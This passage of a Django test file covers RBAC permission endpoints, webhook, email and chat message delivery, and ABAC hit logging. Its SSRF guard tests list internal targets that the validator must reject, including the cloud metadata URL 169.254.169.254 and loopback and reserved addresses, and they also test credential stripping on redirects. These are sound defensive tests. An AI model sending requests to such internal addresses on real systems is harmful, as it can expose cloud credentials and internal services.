        self.assertTrue(has_permission(self.admin, 'menu:view'))

    def test_frontend_permissions_expose_catalog(self):
        response = self.client.get('/admin/api/rbac/frontend/permissions/')
        self.assertEqual(response.status_code, 200)
        data = response.json()['data']
        self.assertIn('/static/layui/pages/menu.html', data['page_permissions'])
        self.assertIn('/static/layui/pages/dict.html', data['page_permissions'])
        self.assertIn('menu:view', data['permission_catalog'])
        self.assertIn('dict:view', data['permission_catalog'])
        self.assertTrue(any(item['value'] == 'add' for item in data['button_actions']))

    def test_generate_menu_buttons_is_idempotent_and_replaces(self):
        from .button_generator import generate_menu_buttons
        from .models import Menu

        menu = Menu.objects.create(name='审计权限菜单', permission='audit:view', menu_type=2)
        first = generate_menu_buttons(menu, ['view', 'add'], replace=True)
        second = generate_menu_buttons(menu, ['view', 'add'], replace=True)
        self.assertEqual(first['created'], ['audit:view', 'audit:add'])
        self.assertEqual(second['created'], [])
        self.assertTrue(Menu.objects.filter(parent=menu, permission='audit:add').exists())
        generated = generate_menu_buttons(menu, ['delete'], replace=True)
        self.assertEqual(generated['removed'], ['audit:view', 'audit:add'])
        self.assertFalse(Menu.objects.filter(parent=menu, permission='audit:add').exists())

    def test_generate_permissions_api_requires_menu_edit(self):
        from .models import Menu

        menu = Menu.objects.create(name='审计生成权限', permission='auditgen:view', menu_type=2)
        limited = get_user_model().objects.create_user(username='audit_gen_limited', password='pass12345')
        client = Client()
        force_login_with_token(client, limited)
        response = client.post(
            '/admin/api/rbac/menus/%s/generate-permissions/' % menu.pk,
            {'actions': ['add']}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 403)
        response = self.client.post(
            '/admin/api/rbac/menus/%s/generate-permissions/' % menu.pk,
            {'actions': ['add']}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        self.assertTrue(Menu.objects.filter(parent=menu, permission='auditgen:add').exists())

    def test_generate_permissions_ui_is_available_for_menu_editors(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/menu.html').read_text(encoding='utf-8')
        self.assertIn("event: 'generatePermissions'", source)
        self.assertIn("LayuiUI.hasPerm('menu:edit')", source)
        self.assertIn("/generate-permissions/", source)
        self.assertIn('actions: values', source)
        self.assertIn('replace: true', source)

    def test_abac_debug_page_is_registered_and_wired(self):
        from .permission_registry import PAGE_PERMISSIONS

        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/abac-debug.html').read_text(encoding='utf-8')
        command = (root / 'django_layuix/rbac/management/commands/init_menu.py').read_text(encoding='utf-8')
        self.assertEqual(PAGE_PERMISSIONS['/static/layui/pages/abac-debug.html'], 'abac:debug')
        self.assertIn('/admin/api/rbac/abac/debug/', source)
        self.assertIn("t('abac.debugTitle')", source)
        self.assertIn('/static/layui/pages/abac-debug.html', command)

    def test_virtual_table_supports_server_paging_and_persisted_widths(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/js/common.js').read_text(encoding='utf-8')
        for token in ('pageMode', 'loadPage', 'localStorage', 'layuix-virtual-resizer'):
            self.assertIn(token, source)

    def test_svelte_ssr_prefetch_helper_exists(self):
        root = Path(__file__).resolve().parents[2]
        core = (root / 'django_layuix/static/sdk/core/permission-client.js').read_text(encoding='utf-8')
        server = (root / 'django_layuix/static/sdk/svelte/server.js').read_text(encoding='utf-8')
        self.assertIn('prefetchPermissions', core)
        self.assertIn('prefetchServerPermissions', server)
        self.assertIn('event.fetch', server)


class MessageFormatTests(TestCase):
    """消息模板富格式与变量渲染测试。"""

    def test_webhook_headers_as_json_string(self):
        """前端提交的 headers 是 JSON 字符串，发送时应正确解析而非 dict(str) 报错。"""
        from unittest import mock
        from .models import MessageChannel
        from .message_push import send_message

        channel = MessageChannel(
            channel_type='webhook',
            config={'url': 'https://example.com/hook', 'headers': '{"X-App-Id":"demo-app"}'},
        )
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 443, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value.text = '{"ok":true}'
            result = send_message(channel, '标题', '正文')
        self.assertTrue(result['ok'], result)
        headers = client.request.call_args.kwargs['headers']
        self.assertEqual(headers['X-App-Id'], 'demo-app')

    def test_cross_domain_redirect_strips_auth_headers(self):
        from unittest import mock
        from .message_push import _http_post

        redirect = mock.Mock()
        redirect.status_code = 302
        redirect.headers = {'Location': 'https://other.example/hook'}
        ok = mock.Mock()
        ok.status_code = 200
        ok.headers = {}
        ok.text = 'ok'
        ok.raise_for_status = mock.Mock()

        def fake_resolve(url):
            host = 'other.example' if 'other.example' in url else 'example.com'
            return (url, host, 443, '93.184.216.34')

        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip', side_effect=fake_resolve), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.side_effect = [redirect, ok]
            _http_post('https://example.com/hook', {}, headers={
                'Authorization': 'Bearer secret', 'X-Api-Key': 'key123', 'X-App': 'demo',
            })
        first_headers = client.request.call_args_list[0].kwargs['headers']
        second_headers = client.request.call_args_list[1].kwargs['headers']
        self.assertEqual(first_headers['Authorization'], 'Bearer secret')
        self.assertNotIn('Authorization', second_headers)
        self.assertNotIn('X-Api-Key', second_headers)
        self.assertEqual(second_headers['X-App'], 'demo')

    def test_credentials_not_restored_on_redirect_back(self):
        """A→B→A 重定向链中，凭证一旦跨域剥离就不再恢复。"""
        from unittest import mock
        from .message_push import _http_post

        def make_redirect(location):
            r = mock.Mock()
            r.status_code = 302
            r.headers = {'Location': location}
            return r

        ok = mock.Mock()
        ok.status_code = 200
        ok.headers = {}
        ok.text = 'ok'
        ok.raise_for_status = mock.Mock()

        def fake_resolve(url):
            if 'b.example' in url:
                host = 'b.example'
            else:
                host = 'example.com'
            return (url, host, 443, '93.184.216.34')

        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip', side_effect=fake_resolve), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.side_effect = [
                make_redirect('https://b.example/hook'),
                make_redirect('https://example.com/hook'),
                ok,
            ]
            _http_post('https://example.com/hook', {}, headers={'Authorization': 'Bearer secret'})
        headers_list = [call.kwargs['headers'] for call in client.request.call_args_list]
        self.assertEqual(headers_list[0]['Authorization'], 'Bearer secret')
        self.assertNotIn('Authorization', headers_list[1])
        self.assertNotIn('Authorization', headers_list[2], '跳回原域名不应恢复已剥离的凭证')

    def test_https_to_http_redirect_is_blocked(self):
        from unittest import mock
        from .message_push import _http_post, MessagePushError

        redirect = mock.Mock()
        redirect.status_code = 302
        redirect.headers = {'Location': 'http://example.com/hook'}
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 80, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value = redirect
            with self.assertRaises(MessagePushError) as ctx:
                _http_post('https://example.com/hook', {})
        self.assertIn('HTTPS', str(ctx.exception))

    def test_redirect_to_internal_is_blocked(self):
        from unittest import mock
        import httpx
        from .message_push import _http_post, MessagePushError

        redirect = mock.Mock()
        redirect.status_code = 302
        redirect.headers = {'Location': 'http://127.0.0.1:8080/admin'}
        def fake_resolve(url):
            if '127.0.0.1' in url or '169.254' in url:
                raise MessagePushError('消息推送地址不允许指向内网或保留地址')
            return (url, 'example.com', 443, '93.184.216.34')

        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip', side_effect=fake_resolve), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value = redirect
            with self.assertRaises(MessagePushError) as ctx:
                _http_post('https://example.com/hook', {})
        self.assertIn('内网或保留地址', str(ctx.exception))
        # 必须只发一次请求：内网地址没有被访问
        self.assertEqual(client.request.call_count, 1)

    def test_body_json_variable_with_quotes_and_backslash(self):
        from unittest import mock
        from .models import MessageChannel
        from .message_push import send_message

        ch = MessageChannel(channel_type='webhook', config={
            'url': 'https://example.com/hook',
            'body_json': '{"text":"{{msg}}"}',
        })
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 443, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value.text = '{}'
            result = send_message(ch, '标题', '正文', context={'msg': '他说"你好"\\path'})
        self.assertTrue(result['ok'], result)
        payload = client.request.call_args.kwargs['json']
        self.assertEqual(payload['text'], '他说"你好"\\path')

    def test_header_value_keeps_ascii_symbols(self):
        from .message_push import _parse_headers

        headers = _parse_headers('{"X-Path":"/api/中文?a=1&b=2"}')
        self.assertEqual(headers['X-Path'], '/api/%E4%B8%AD%E6%96%87?a=1&b=2')

    def test_custom_auth_header_stripped_on_cross_domain(self):
        from unittest import mock
        from .message_push import _http_post

        redirect = mock.Mock()
        redirect.status_code = 302
        redirect.headers = {'Location': 'https://other.example/hook'}
        ok = mock.Mock()
        ok.status_code = 200
        ok.headers = {}
        ok.text = 'ok'
        ok.raise_for_status = mock.Mock()

        def fake_resolve(url):
            host = 'other.example' if 'other.example' in url else 'example.com'
            return (url, host, 443, '93.184.216.34')

        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip', side_effect=fake_resolve), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.side_effect = [redirect, ok]
            _http_post('https://example.com/hook', {}, headers={'X-Api-Token': 'SECRET', 'X-App': 'demo'})
        second = client.request.call_args_list[1].kwargs['headers']
        self.assertNotIn('X-Api-Token', second)
        self.assertEqual(second['X-App'], 'demo')

    def test_custom_body_json_as_payload(self):
        from unittest import mock
        from .models import MessageChannel
        from .message_push import send_message, _parse_body_json, MessagePushError

        ch = MessageChannel(channel_type='webhook', config={
            'url': 'https://example.com/hook',
            'body_json': '{"event":"test","msg":"中文正文","who":"{{user}}"}',
        })
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 443, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value.text = '{}'
            result = send_message(ch, '标题', '正文', context={'user': '张三'})
        self.assertTrue(result['ok'], result)
        payload = client.request.call_args.kwargs['json']
        self.assertEqual(payload['event'], 'test')
        self.assertEqual(payload['msg'], '中文正文')
        self.assertEqual(payload['who'], '张三')
        self.assertNotIn('subject', payload)  # 自定义 body 完全替代标准消息体

        with self.assertRaises(MessagePushError):
            _parse_body_json('not json')
        with self.assertRaises(MessagePushError):
            _parse_body_json('[1,2]')

    def test_parse_headers_auto_encodes_non_ascii_values(self):
        from .message_push import _parse_headers, _encoded_header_names, MessagePushError
        from urllib.parse import unquote

        # 键 ASCII、值中文：自动 URL 编码，而非报错
        result = _parse_headers('{"key1":"测试验证test123"}')
        self.assertEqual(result['key1'], '%E6%B5%8B%E8%AF%95%E9%AA%8C%E8%AF%81test123')
        self.assertEqual(unquote(result['key1']), '测试验证test123')
        self.assertEqual(_encoded_header_names('{"key1":"测试验证test123"}'), ['key1'])
        # 键中文仍是协议不允许，必须报错
        with self.assertRaises(MessagePushError) as ctx:
            _parse_headers('{"中文键":"value"}')
        self.assertIn('名称', str(ctx.exception))
        self.assertEqual(_parse_headers('{"X-App":"demo"}'), {'X-App': 'demo'})

    def test_feishu_payload_receives_at(self):
        from .message_push import build_payload

        payload = build_payload('feishu', '标题', '正文', 'markdown',
                                at={'user_ids': ['ou_abc'], 'all': True})
        text = payload['card']['elements'][0]['text']['content']
        self.assertIn('<at id=ou_abc></at>', text)
        self.assertIn('<at id=all></at>', text)

    def test_send_feishu_passes_at_to_payload(self):
        from unittest import mock
        from .models import MessageChannel
        from .message_push import send_message

        channel = MessageChannel(channel_type='feishu', config={
            'webhook': 'https://open.feishu.cn/open-apis/bot/v2/hook/demo',
        })
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'open.feishu.cn', 443, '1.2.3.4')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value.text = '{}'
            result = send_message(channel, '标题', '正文',
                                  at={'user_ids': ['ou_abc'], 'all': True})
        self.assertTrue(result['ok'], result)
        body = client.request.call_args.kwargs['json']
        text = body['card']['elements'][0]['text']['content']
        self.assertIn('<at id=ou_abc></at>', text)
        self.assertIn('<at id=all></at>', text)

    def test_http_post_uses_httpx_with_default_headers(self):
        from unittest import mock
        import httpx
        from .message_push import _http_post

        response = mock.Mock()
        response.text = '{"ok":true}'
        response.raise_for_status = mock.Mock()
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 443, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value = response
            result = _http_post('https://example.com/hook', {'a': 1}, headers={'X-Custom': 'v'})
        self.assertEqual(result, '{"ok":true}')
        call = client.request.call_args
        # DNS pinning：连接 IP，Host/SNI 保留原域名
        self.assertEqual(call.args[0], 'POST')
        self.assertEqual(call.args[1], 'https://93.184.216.34/hook')
        headers = call.kwargs['headers']
        self.assertEqual(headers['Host'], 'example.com')
        self.assertEqual(call.kwargs['extensions'], {'sni_hostname': 'example.com'})
        self.assertEqual(headers['User-Agent'], 'django-layuix-message-push/1.0')
        self.assertEqual(headers['X-Custom'], 'v')

        # HTTP 错误只保留状态码，第三方响应体不得进入异常
        from .message_push import MessagePushError
        err_response = mock.Mock()
        err_response.status_code = 403
        err_response.text = 'blocked by cdn'
        err = httpx.HTTPStatusError(
            '403', request=mock.Mock(), response=err_response,
        )
        response.raise_for_status.side_effect = err
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 443, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value = response
            with self.assertRaises(MessagePushError) as ctx:
                _http_post('https://example.com/hook', {})
        self.assertIn('403', str(ctx.exception))
        self.assertNotIn('blocked by cdn', str(ctx.exception))

    def test_merge_masked_config_restores_string_headers_secrets(self):
        import json
        from django_layuix.rbac.views import _merge_masked_config

        real = json.dumps({'Authorization': 'Bearer real-secret', 'X-App': 'demo'})
        old = {'headers': real, 'token': 'real-token'}
        masked = {'headers': '{"Authorization":"******","X-App":"demo"}', 'token': '******'}
        merged = _merge_masked_config(old, masked)
        restored = json.loads(merged['headers'])
        self.assertEqual(restored['Authorization'], 'Bearer real-secret')
        self.assertEqual(restored['X-App'], 'demo')
        self.assertEqual(merged['token'], 'real-token')

    def test_mask_config_keeps_headers_visible_but_masks_sensitive_inner_keys(self):
        import json
        from .models import MessageChannel

        headers = json.dumps({
            'X-App-Id': 'demo-app',
            'Authorization': 'Bearer secret-token',
            'Cookie': 'session=abc',
        })
        masked = MessageChannel.mask_config({'headers': headers, 'token': 'abc'})
        shown = json.loads(masked['headers'])
        self.assertEqual(shown['X-App-Id'], 'demo-app', '普通请求头应明文展示便于排查')
        self.assertEqual(shown['Authorization'], '******')
        self.assertEqual(shown['Cookie'], '******')
        self.assertEqual(masked['token'], '******')

    def test_build_payload_by_channel_and_format(self):
        from .message_push import build_payload

        ding = build_payload('dingtalk', '告警', '**正文**', 'markdown')
        self.assertEqual(ding['msgtype'], 'markdown')
        self.assertEqual(ding['markdown']['title'], '告警')
        self.assertIn('**正文**', ding['markdown']['text'])

        wecom = build_payload('wecom', '告警', '内容', 'markdown')
        self.assertEqual(wecom['msgtype'], 'markdown')
        self.assertIn('### 告警', wecom['markdown']['content'])

        feishu = build_payload('feishu', '告警', '## 标题\n内容', 'markdown')
        self.assertEqual(feishu['msg_type'], 'interactive')
        self.assertEqual(feishu['card']['elements'][0]['text']['tag'], 'lark_md')
        self.assertNotIn('##', feishu['card']['elements'][0]['text']['content'])
        self.assertEqual(feishu['card']['header']['title']['content'], '告警')

        plain = build_payload('dingtalk', '告警', '内容', 'text')
        self.assertEqual(plain['msgtype'], 'text')

        html = build_payload('feishu', '告警', '<p>内容</p>', 'html')
        self.assertEqual(html['msg_type'], 'interactive')
        self.assertIn('内容', html['card']['elements'][0]['text']['content'])

    def test_render_template_variables(self):
        from .message_push import render_template

        result = render_template('你好 {{name}}，时间 {{time}}，未知 {{missing}}',
                                 {'name': '张三', 'time': '2026-12-03'})
        self.assertIn('你好 张三', result)
        self.assertIn('时间 2026-12-03', result)
        self.assertIn('{{missing}}', result)

    def test_html_to_text_strips_tags(self):
        from .message_push import _html_to_text

        text = _html_to_text('<style>x{}</style><p>第一行<br>第二行</p>'
                             '<a href="https://example.com">报告</a>')
        self.assertIn('第一行', text)
        self.assertIn('第二行', text)
        self.assertIn('报告: https://example.com', text)
        self.assertNotIn('<', text)

    def test_at_mentions_payload(self):
        from .message_push import build_payload

        ding = build_payload('dingtalk', '告警', '内容', 'markdown', at={
            'mobiles': '13800001111', 'user_ids': ['user1'], 'all': False,
        })
        self.assertEqual(ding['at']['atMobiles'], ['13800001111'])
        self.assertEqual(ding['at']['atUserIds'], ['user1'])
        self.assertIn('@13800001111', ding['markdown']['text'])
        self.assertIn('@user1', ding['markdown']['text'])

        ding_all = build_payload('dingtalk', '告警', '内容', 'text', at={'all': True})
        self.assertTrue(ding_all['at']['isAtAll'])
        self.assertIn('@all', ding_all['text']['content'])

        wecom = build_payload('wecom', '告警', '内容', 'markdown', at={
            'user_ids': ['zhangsan', 'lisi'],
        })
        self.assertIn('<@zhangsan>', wecom['markdown']['content'])
        self.assertIn('<@lisi>', wecom['markdown']['content'])

        wecom_text = build_payload('wecom', '告警', '内容', 'text', at={
            'mobiles': ['13800001111'],
        })
        self.assertEqual(wecom_text['text']['mentioned_mobile_list'], ['13800001111'])

    def test_resolve_email_recipients(self):
        from django.contrib.auth import get_user_model
        from .message_push import resolve_email_recipients

        User = get_user_model()
        user = User.objects.create_user(
            username='mail_recipient', password='pass12345', email='recipient@example.com',
        )
        result = resolve_email_recipients([
            {'type': 'user', 'id': user.pk},
            {'type': 'email', 'email': 'external@example.com'},
            '用户名 (legacy@example.com)',
        ])
        self.assertEqual(result, ['recipient@example.com', 'external@example.com', 'legacy@example.com'])

        # 历史逗号分隔格式
        self.assertEqual(resolve_email_recipients('a@example.com,b@example.com'),
                         ['a@example.com', 'b@example.com'])
        # 去重
        self.assertEqual(resolve_email_recipients([
            {'type': 'email', 'email': 'a@example.com'}, 'a@example.com',
        ]), ['a@example.com'])

    def test_send_message_recipients_override(self):
        from unittest import mock
        from .models import MessageChannel
        from .message_push import send_message

        channel = MessageChannel(channel_type='email', config={'recipients': 'default@example.com'})
        with mock.patch('django_layuix.rbac.message_push.EmailMultiAlternatives') as email_cls:
            send_message(channel, '标题', '正文', recipients_override='override@example.com')
        self.assertEqual(email_cls.call_args[0][3], ['override@example.com'])

    def test_mail_config_from_system_settings(self):
        import json
        from .models import MessageChannel, SystemConfig
        from .message_push import get_mail_config, send_message

        SystemConfig.objects.update_or_create(key='mail_config', defaults={
            'value': json.dumps({'default_from_email': '系统发件人 <sys@example.com>'}),
            'config_type': 'json',
        })
        self.assertEqual(get_mail_config().get('default_from_email'),
                         '系统发件人 <sys@example.com>')

        channel = MessageChannel(channel_type='email', config={'recipients': 'a@example.com'})
        with mock.patch('django_layuix.rbac.message_push.EmailMultiAlternatives') as email_cls:
            result = send_message(channel, '标题', '正文')
        self.assertTrue(result['ok'], result)
        self.assertEqual(email_cls.call_args[0][2], '系统发件人 <sys@example.com>')

    def test_feishu_at_tags(self):
        from .message_push import build_payload

        payload = build_payload('feishu', '告警', '内容', 'markdown', at={
            'user_ids': ['ou_abc123'], 'all': True,
        })
        text = payload['card']['elements'][0]['text']['content']
        self.assertIn('<at id=ou_abc123></at>', text)
        self.assertIn('<at id=all></at>', text)

    def test_email_markdown_wrapped_as_html_card(self):
        from unittest import mock
        from .models import MessageChannel
        from .message_push import send_message

        channel = MessageChannel(
            channel_type='email', config={'recipients': 'a@example.com'},
        )
        with mock.patch('django_layuix.rbac.message_push.EmailMultiAlternatives') as email_cls:
            result = send_message(channel, '标题', '**正文**', template_type='markdown')
        self.assertTrue(result['ok'], result)
        email_cls.assert_called_once()
        attach_args = email_cls.return_value.attach_alternative.call_args[0]
        html_body = attach_args[0]
        self.assertEqual(attach_args[1], 'text/html')
        self.assertIn('<strong>正文</strong>', html_body)
        self.assertIn('标题', html_body)

    def test_default_values_fallback(self):
        from .message_push import render_template, send_message

        self.assertEqual(render_template('{{title}}:{{name}}', {'title': 'A'}), 'A:{{name}}')

        from unittest import mock
        from .models import MessageChannel
        channel = MessageChannel(channel_type='api', config={'endpoint': 'https://example.com/hook'})
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 443, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value.text = '{}'
            result = send_message(channel, '{{title}}', '{{content}}',
                                  context={'title': '显式'}, default_values={'title': '默认', 'content': '内容'})
        self.assertTrue(result['ok'], result)
        payload = client.request.call_args.kwargs['json']
        self.assertEqual(payload['subject'], '显式')
        self.assertEqual(payload['content'], '内容')

    def test_default_template_lookup(self):
        from .models import MessageTemplate

        template = MessageTemplate.objects.create(
            name='默认测试模板', code='default_test', template_type='markdown',
            subject='标题', content='内容', is_default=True,
        )
        found = MessageTemplate.get_default_template('markdown')
        self.assertEqual(found.pk, template.pk)
        self.assertIsNone(MessageTemplate.get_default_template('html'))

    def test_send_to_multiple_channel_targets(self):
        from unittest import mock
        from django.contrib.auth import get_user_model
        from .models import MessageChannel, MessageSendLog

        User = get_user_model()
        user = User.objects.create_superuser(
            username='multi_send_admin', password='pass12345', email='multi@example.com',
        )
        force_login_with_token(self.client, user)
        ids = []
        for name, code in (('群A', 'multi_a'), ('群B', 'multi_b')):
            row = MessageChannel.objects.create(
                name=name, code=code, channel_type='dingtalk',
                config={'webhook': 'https://oapi.dingtalk.com/robot/send?access_token=demo'},
                enabled=True,
            )
            ids.append(row.pk)

        with mock.patch('django_layuix.rbac.message_push._validate_webhook_url',
                        side_effect=lambda url: url), \
             mock.patch('django_layuix.rbac.message_push._http_post', return_value='{}'):
            res = self.client.post('/admin/api/rbac/message/send/', {
                'channel_ids': ids, 'subject': '群发', 'content': '正文',
            }, content_type='application/json')
        self.assertEqual(res.status_code, 200, res.content[:200])
        data = res.json()['data']
        self.assertEqual(data['total'], 2)
        self.assertEqual(data['success'], 2)
        self.assertEqual(MessageSendLog.objects.filter(channel_id__in=ids).count(), 2)

    def test_dingtalk_sign_url_has_no_spaces(self):
        from unittest import mock
        from .models import MessageChannel
        from .message_push import send_message

        channel = MessageChannel(
            channel_type='dingtalk',
            config={'webhook': 'https://oapi.dingtalk.com/robot/send?access_token=demo',
                    'secret': 'SEC'},
        )
        with mock.patch('django_layuix.rbac.message_push._validate_webhook_url',
                        side_effect=lambda url: url), \
             mock.patch('django_layuix.rbac.message_push._http_post',
                        return_value='{}') as post_mock:
            result = send_message(channel, '标题', '正文')
        self.assertTrue(result['ok'], result)
        called_url = post_mock.call_args[0][0]
        self.assertNotIn(' ', called_url)
        self.assertIn('timestamp=', called_url)
        self.assertIn('sign=', called_url)
        self.assertEqual(called_url.count('&'), 2)
        # 签名只能 URL 编码一次，不能出现 %25（双重编码）
        from urllib.parse import parse_qs, urlparse
        query = parse_qs(urlparse(called_url).query)
        sign_value = query['sign'][0]
        self.assertNotIn('%', sign_value, '签名被双重 URL 编码')
        self.assertTrue(sign_value.endswith('='), 'base64 填充丢失')


class SsrfGuardTests(SimpleTestCase):
    """SSRF 防护真实校验：不 mock 校验函数，仅替换 DNS 与 HTTP 传输边界。"""

    def test_literal_internal_addresses_are_rejected(self):
        from .message_push import MessagePushError, _validate_webhook_url

        for url in (
            'http://127.0.0.1/hook',
            'http://169.254.169.254/latest/meta-data/',
            'http://[::ffff:127.0.0.1]/hook',
        ):
            with self.subTest(url=url):
                with self.assertRaises(MessagePushError):
                    _validate_webhook_url(url)

    def test_multicast_unspecified_and_reserved_addresses_are_rejected(self):
        """组播、未指定与保留地址必须被真实校验拒绝。"""
        from .message_push import MessagePushError, _validate_webhook_url

        for url in (
            'http://224.0.0.1/hook',
            'http://0.0.0.0/hook',
            'http://240.0.0.1/hook',
        ):
            with self.subTest(url=url):
                with self.assertRaises(MessagePushError):
                    _validate_webhook_url(url)

    def test_private_dns_answer_is_rejected(self):
        import socket
        from .message_push import MessagePushError, _validate_webhook_url

        private_answer = [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('10.0.0.8', 80))]
        with mock.patch(
            'django_layuix.rbac.message_push.socket.getaddrinfo',
            return_value=private_answer,
        ):
            with self.assertRaises(MessagePushError):
                _validate_webhook_url('http://public.example/hook')

    def test_pinned_url_uses_validated_public_ip(self):
        import socket
        from .message_push import _pinned_request_url

        public_answer = [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('93.184.216.34', 80))]
        with mock.patch(
            'django_layuix.rbac.message_push.socket.getaddrinfo',
            return_value=public_answer,
        ):
            pinned_url, host, port = _pinned_request_url('http://public.example/hook')
        self.assertEqual(pinned_url, 'http://93.184.216.34/hook')
        self.assertEqual(host, 'public.example')
        self.assertEqual(port, 80)

    def test_redirect_to_internal_host_is_rejected_with_real_validation(self):
        import socket
        from .message_push import MessagePushError, _http_post

        def fake_getaddrinfo(host, port):
            address = '10.0.0.5' if host == 'internal.example' else '93.184.216.34'
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, '', (address, port or 80))]

        redirect = mock.Mock()
        redirect.status_code = 302
        redirect.headers = {'Location': 'http://internal.example/admin'}
        with mock.patch(
            'django_layuix.rbac.message_push.socket.getaddrinfo',
            side_effect=fake_getaddrinfo,
        ), mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value = redirect
            with self.assertRaises(MessagePushError):
                _http_post('http://public.example/hook', {})
        self.assertEqual(client.request.call_count, 1)


class AbacHitLogTests(SimpleTestCase):
    """ABAC 内存命中日志容量与副本隔离。"""

    def setUp(self):
        from .abac import clear_abac_hit_log

        clear_abac_hit_log()
        self.addCleanup(clear_abac_hit_log)

    def test_hit_log_is_bounded_and_keeps_latest(self):
        from .abac import (
            ABAC_HIT_LOG, ABAC_HIT_LOG_MAXLEN, get_abac_hit_log, record_abac_hit,
        )

        total = ABAC_HIT_LOG_MAXLEN + 50
        for index in range(total):
            record_abac_hit('resource.id == %s' % index)

        hits = get_abac_hit_log()
        self.assertEqual(len(hits), ABAC_HIT_LOG_MAXLEN)
        self.assertEqual(ABAC_HIT_LOG.maxlen, ABAC_HIT_LOG_MAXLEN)
        self.assertEqual(hits[-1]['expression'], 'resource.id == %s' % (total - 1))
        self.assertEqual(hits[0]['expression'], 'resource.id == 50')

    def test_clear_returns_count_and_get_returns_independent_copy(self):
        from .abac import clear_abac_hit_log, get_abac_hit_log, record_abac_hit

        for index in range(3):
            record_abac_hit('flag_%s' % index)

        snapshot = get_abac_hit_log()
        snapshot[0]['expression'] = 'mutated'
        snapshot.pop()
        self.assertEqual(len(get_abac_hit_log()), 3)
        self.assertEqual(get_abac_hit_log()[0]['expression'], 'flag_0')
        self.assertEqual(clear_abac_hit_log(), 3)
        self.assertEqual(get_abac_hit_log(), [])

    def test_nested_hit_log_context_and_matched_rules_are_deep_copied(self):
        """修改返回值的嵌套结构不得污染内部命中日志。"""
        from .abac import ABAC_HIT_LOG, get_abac_hit_log, record_abac_hit

        record_abac_hit(
            'resource.owner_id == user.id',
            context={'user': {'id': 7}, 'resource': {'owner_id': 7}},
            allowed=True, reason='match', matched_rules=['rule-owner'],
        )
        snapshot = get_abac_hit_log()
        snapshot[0]['context']['user']['id'] = 999
        snapshot[0]['context_summary']['resource']['owner_id'] = 999
        snapshot[0]['matched_rules'].append('injected')

        internal = ABAC_HIT_LOG[0]
        self.assertEqual(internal['context']['user']['id'], 7)
        self.assertEqual(internal['context_summary']['resource']['owner_id'], 7)
        self.assertEqual(internal['matched_rules'], ['rule-owner'])


    def test_concurrent_record_hits_are_bounded(self):
        """并发写入命中日志不抛异常且长度受 maxlen 约束。"""
        from concurrent.futures import ThreadPoolExecutor
        from threading import Barrier

        from .abac import ABAC_HIT_LOG_MAXLEN, get_abac_hit_log, record_abac_hit

        workers, per_worker = 6, 80
        barrier = Barrier(workers)

        def write(index):
            barrier.wait(timeout=15)
            for step in range(per_worker):
                record_abac_hit(
                    'concurrent-%s-%s' % (index, step),
                    context={'user': {'id': index}},
                    matched_rules=['rule-%s' % index],
                )
            return index

        with ThreadPoolExecutor(max_workers=workers) as pool:
            done = list(pool.map(write, range(workers)))

        self.assertEqual(len(done), workers)
        self.assertLessEqual(len(get_abac_hit_log()), ABAC_HIT_LOG_MAXLEN)

    def test_concurrent_get_snapshots_are_independent(self):
        """并发读取返回独立快照，篡改快照不影响内部日志。"""
        from concurrent.futures import ThreadPoolExecutor
        from threading import Barrier

        from .abac import ABAC_HIT_LOG_MAXLEN, get_abac_hit_log, record_abac_hit

        workers, per_worker = 6, 40
        barrier = Barrier(workers)
        observed = []

        for step in range(per_worker):
            record_abac_hit('snapshot-seed-%s' % step, matched_rules=['seed'])

        def read(index):
            barrier.wait(timeout=15)
            for _ in range(per_worker):
                snapshot = get_abac_hit_log()
                observed.append(len(snapshot))
                if snapshot:
                    snapshot[0]['matched_rules'].append('polluted')
                    snapshot[0]['context']['polluted'] = True
            return index

        with ThreadPoolExecutor(max_workers=workers) as pool:
            done = list(pool.map(read, range(workers)))

        self.assertEqual(len(done), workers)
